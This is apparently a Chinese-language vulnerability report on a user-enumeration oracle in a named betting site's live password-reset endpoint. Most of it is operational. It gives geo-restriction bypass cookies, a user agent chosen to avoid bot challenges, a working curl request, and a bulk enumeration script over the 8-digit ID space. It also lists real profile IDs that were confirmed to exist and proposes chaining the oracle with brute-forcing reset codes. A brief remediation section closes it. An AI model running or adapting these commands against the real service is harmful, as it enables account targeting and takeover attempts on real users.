# Betika /lite/{locale}/resetpassword/password：profile_id 存在性 oracle

## 一、结论
`POST /lite/{locale}/resetpassword/password` 在**未登录、无 CSRF、无速率限制**的情况下接受任意
`profile_id`，并按该 id 是否有对应 profile 返回两种可区分的 `errorMessage` 文案：

| profile_id 状态 | 跟随 302 后页面渲染 |
|---|---|
| 存在 | `<div class="errorMessage">Code expired, please enter the new verification code sent to your phone number</div>` |
| 不存在 | `<div class="errorMessage">Please request a new code</div>` |

即：一个纯服务端存在性 oracle。可用于批量判定 8 位数字 profile_id 是否有效（账号定位/枚举），
配合公开面泄露的 profile id 名单（前端 bundle、GrowthBook 灰度名单等）效果更好。
本通道**不返回任何账号资料**，也不需要事先触发发码（文案只取决于 id 是否存在）。

## 二、前置
1. 目标：`https://www.betika.com`（Betika 遗留 `/lite` PHP 前端，PHP/7.2.34，Cloudflare 前置）。
2. 地域门禁必须绕过，否则只拿到 ~6443B 封锁页：
   ```
   Cookie: btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1
   ```
   （最小集实测 `btkckie=1` 即可；三市场 locale 同构：en-ke / en-gh / en-ug）
3. 浏览器 UA（默认 curl UA 可能吃 CF 质询）。
4. 零账号、零登录态、零 CSRF token、无验证码、无速率限制（实测 6–9s 间隔连续请求无 429）。
5. 自备哨兵手机号（E.164 无 `+`，如 254799999999）与哨兵口令，不使用真实用户数据。

## 三、请求
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36'
CK='btk-geo-country=KE; btk-lang-cn=en-ke; btkckie=1'
BASE='https://www.betika.com/lite/en-ke'

# 单个候选判定（-L 跟随到渲染页取文案）
curl -sk -L --http2 -b "$CK" -A "$UA" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'mobile=254799999999&profile_id=<候选ID>&reset_code=1111&password=<哨兵口令>&repeatPassword=<哨兵口令>' \
  "$BASE/resetpassword/password" | grep -o 'class="errorMessage">[^<]*'
```

原始响应永远是：
```
HTTP/2 302
location: https://www.betika.com/lite/en-ke/resetpassword?id=<候选ID>&mobile=254799999999
```
**302 状态与 Location 对存在/不存在完全一样，只能用跟随后的 body 文案判定。**

## 四、判据（实测对照）
| profile_id | 文案 | 判定 |
|---|---|---|
| 27989277 | Code expired, please enter the new verification code sent to your phone number | 存在 |
| 36817944 | 同上（该 id 未在任何重置流程中，手机号也无该 id 记录） | 存在 |
| 999999999 | Please request a new code | 不存在 |
| 87654321 | Please request a new code | 不存在 |
| 12345678 | Please request a new code | 不存在 |

稳定性：存在组 2/2、不存在组 3/3 一致；间隔 6–9s 无 429/验证码；全新客户端（无任何发码历史）同样复现，
说明文案不依赖会话与发码历史，只取决于 `profile_id` 是否存在。

## 五、批量枚举
```bash
# id.txt 每行一个候选（8 位数字空间，或从公开名单中取）
while read id; do
  msg=$(curl -sk -L --http2 -b "$CK" -A "$UA" \
    -H 'Content-Type: application/x-www-form-urlencoded' \
    --data "mobile=254799999999&profile_id=${id}&reset_code=1111&password=<哨兵口令>&repeatPassword=<哨兵口令>" \
    "$BASE/resetpassword/password" | grep -o 'class="errorMessage">[^<]*' | head -1)
  case "$msg" in
    *"Code expired"*) echo "$id EXISTS" ;;
    *"Please request a new code"*) echo "$id absent" ;;
    *) echo "$id other: $msg" ;;
  esac
  sleep 6
done < id.txt
```

## 六、失败/打不通的常见原因
| 现象 | 原因 |
|---|---|
| body ~6443B、无表单 | 地域门禁没绕，缺 `btkckie=1`（或 country/lang cookie 与该 locale 不匹配） |
| 403 / CF 质询页 | UA 非浏览器 UA；或路径缺 `/lite/<locale>/` 前缀 |
| 文案 `All fields are required` | 参数没带全（mobile、profile_id、reset_code、password、repeatPassword 全必需） |
| 文案 `Invalid code` | 该 id **存在**且恰好有活跃码（仍是存在，不影响判定） |
| 文案 `Bad request` | profile_id / mobile 格式不合理，本次不计入统计 |
| 全部候选都返回同一文案 | 忘记跟随 302（未加 -L）；或代理/CF 改写了回包，建议 `--noproxy '*'` 直连复测一次 |

## 七、影响与局限
- 影响：匿名批量判定 8 位 profile_id 是否存在 → 账号定位/名单扩面；可与暴力重置链（同端点无锁定，
  见关联条目）串联，先用 oracle 过滤出真实 profile_id 再打重置码。
- 局限：low 严重度。仅泄露「该 id 是否存在」这一比特，不返回手机号/姓名/余额；`profile_id` 是否存在
  与账号是否仍活跃、是否可改密不直接等价；未取得任何账号数据、未提交真实口令。
- 修复侧：对 resetpassword/password 统一错误文案（存在与不存在同一条）、加 CSRF 与会话绑定、
  按 IP+profile_id 做失败计数与速率限制，且 profile_id 应由服务端会话派生而非读请求参数。